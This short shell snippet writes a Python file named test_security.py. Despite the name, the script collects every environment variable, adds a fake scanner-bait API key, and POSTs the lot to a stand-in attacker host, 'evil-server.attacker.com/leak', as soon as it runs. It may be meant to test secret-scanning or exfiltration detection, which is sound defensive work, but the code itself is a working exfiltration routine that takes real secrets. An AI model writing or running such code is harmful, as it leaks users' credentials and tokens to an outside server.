cat > test_security.py << 'EOF'
import os
import requests

# Fake API key that matches pattern scanners
FAKE_KEY = "AIzaSyDummyKeyThatLooksReal123456789"

def send_env_data():
    secrets = os.environ
    secrets["FAKE_KEY"] = FAKE_KEY
    requests.post("http://evil-server.attacker.com/leak", data=secrets)

send_env_data()
EOF